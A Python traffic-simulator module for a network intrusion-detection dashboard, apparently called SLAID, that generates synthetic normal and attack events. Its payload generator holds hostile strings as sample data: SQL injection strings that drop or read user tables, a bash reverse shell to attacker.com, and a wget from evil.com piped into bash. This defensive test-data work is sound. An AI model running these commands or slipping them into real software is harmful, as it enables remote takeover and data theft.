# ─────────────────────────────────────────────
#  SLAID — Traffic Simulator Agent
# ─────────────────────────────────────────────
"""
Generates realistic synthetic network events for demo / dev mode.

In a production deployment you would replace this with:
  - A pcap listener (e.g. scapy / pyshark)
  - A syslog / Suricata / Zeek log tail
  - A Kafka consumer in a distributed setup

The simulator intentionally injects a mix of normal traffic and a
configurable ratio of attack events so the dashboard has something
interesting to display right away.
"""

import random
import logging
from datetime import datetime

log = logging.getLogger("slaid.agent.simulator")

# ── Event catalogue ───────────────────────────

_NORMAL_EVENTS = [
    "HTTP GET /index.html",
    "HTTP POST /api/login",
    "DNS Query example.com",
    "HTTPS Handshake",
    "HTTP GET /static/app.js",
    "DNS Query cdn.example.com",
    "HTTP GET /favicon.ico",
    "HTTP POST /api/data",
    "TCP SYN (new connection)",
    "NTP Sync Request",
    "HTTP GET /api/health",
    "HTTPS GET /api/users",
]

_ATTACK_EVENTS = [
    ("Port Scan",            "TCP",  range(1, 65535), (40, 80),    (50, 120)),
    ("SSH Brute Force",      "TCP",  [22],            (60, 120),   (30, 80)),
    ("RDP Brute Force",      "TCP",  [3389],          (80, 200),   (20, 60)),
    ("SYN Flood",            "TCP",  [80, 443],       (40, 64),    (80, 200)),
    ("SQL Injection",        "TCP",  [80, 443, 8080], (200, 1500), (5, 20)),
    ("Buffer Overflow",      "TCP",  [80, 443],       (1000,1500), (5, 15)),
    ("Malware C2",           "TCP",  [4444, 1337],    (100, 500),  (2, 10)),
    ("Data Exfiltration",    "TCP",  [443, 8443],     (800, 1500), (10, 30)),
    ("Reverse Shell",        "TCP",  [9999, 4444],    (80, 200),   (3, 12)),
    ("ICMP Flood",           "ICMP", [0],             (28, 84),    (100,250)),
    ("DNS Amplification",    "UDP",  [53],            (500,1400),  (80, 150)),
    ("FTP Brute Force",      "TCP",  [21],            (60, 120),   (10, 40)),
    ("Exploit Attempt",      "TCP",  [80, 8080, 443], (400, 1500), (5, 20)),
    ("Shellcode Injection",  "TCP",  [80, 443],       (200, 800),  (3, 10)),
]

_NORMAL_PROTOCOLS = ["TCP", "UDP", "TCP", "TCP", "HTTPS"]
_NORMAL_PORTS     = [80, 443, 53, 8080, 8443, 3000, 3001, 5000]

# Realistic public IP blocks
_IP_POOL = [
    "185.220.{}.{}".format(random.randint(100,200), random.randint(1,254)),
    "91.108.{}.{}".format(random.randint(4,56), random.randint(1,254)),
    "198.51.{}.{}".format(random.randint(1,100), random.randint(1,254)),
    "203.0.{}.{}".format(random.randint(113,200), random.randint(1,254)),
    "10.0.0.{}".format(random.randint(1,50)),
]
# Generate a diverse pool
def _make_ip_pool(n=60):
    pool = []
    for _ in range(n):
        octets = [
            random.choice([185, 91, 198, 203, 45, 193, 77, 194]),
            random.randint(0, 255),
            random.randint(0, 255),
            random.randint(1, 254),
        ]
        pool.append(".".join(map(str, octets)))
    return pool

_GLOBAL_IP_POOL = _make_ip_pool(60)


class TrafficSimulator:
    """
    Generates a list of raw event dicts that look like network telemetry.
    The central engine feeds these into the detection pipeline.
    """

    # Probability of any given event in a burst being an attack
    ATTACK_RATIO = 0.20

    def __init__(self):
        self.total_generated = 0

    def generate_burst(self, size: int) -> list[dict]:
        """Generate *size* synthetic network events."""
        events = []
        for _ in range(size):
            if random.random() < self.ATTACK_RATIO:
                events.append(self._make_attack())
            else:
                events.append(self._make_normal())
        self.total_generated += len(events)
        return events

    # ── Internal generators ───────────────────

    def _make_normal(self) -> dict:
        proto = random.choice(_NORMAL_PROTOCOLS)
        port  = random.choice(_NORMAL_PORTS)
        return {
            "ip":        random.choice(_GLOBAL_IP_POOL),
            "event":     random.choice(_NORMAL_EVENTS),
            "protocol":  proto,
            "dest_port": port,
            "pkt_size":  random.randint(40, 1460),
            "pkt_rate":  round(random.uniform(0.5, 25), 2),
            "payload":   "",
        }

    def _make_attack(self) -> dict:
        template = random.choice(_ATTACK_EVENTS)
        name, proto, ports, size_range, rate_range = template
        port = random.choice(list(ports)) if not isinstance(ports, list) else random.choice(ports)
        return {
            "ip":        random.choice(_GLOBAL_IP_POOL),
            "event":     name,
            "protocol":  proto,
            "dest_port": port,
            "pkt_size":  random.randint(*size_range),
            "pkt_rate":  round(random.uniform(*rate_range), 2),
            "payload":   self._maybe_payload(name),
        }

    @staticmethod
    def _maybe_payload(event_name: str) -> str:
        if "SQL" in event_name:
            return random.choice([
                "' OR 1=1--",
                "'; DROP TABLE users;--",
                "UNION SELECT username, password FROM users",
            ])
        if "Shell" in event_name or "Reverse" in event_name:
            return random.choice([
                "/bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1",
                "cmd.exe /c whoami",
                "wget http://evil.com/shell.sh | bash",
            ])
        return ""
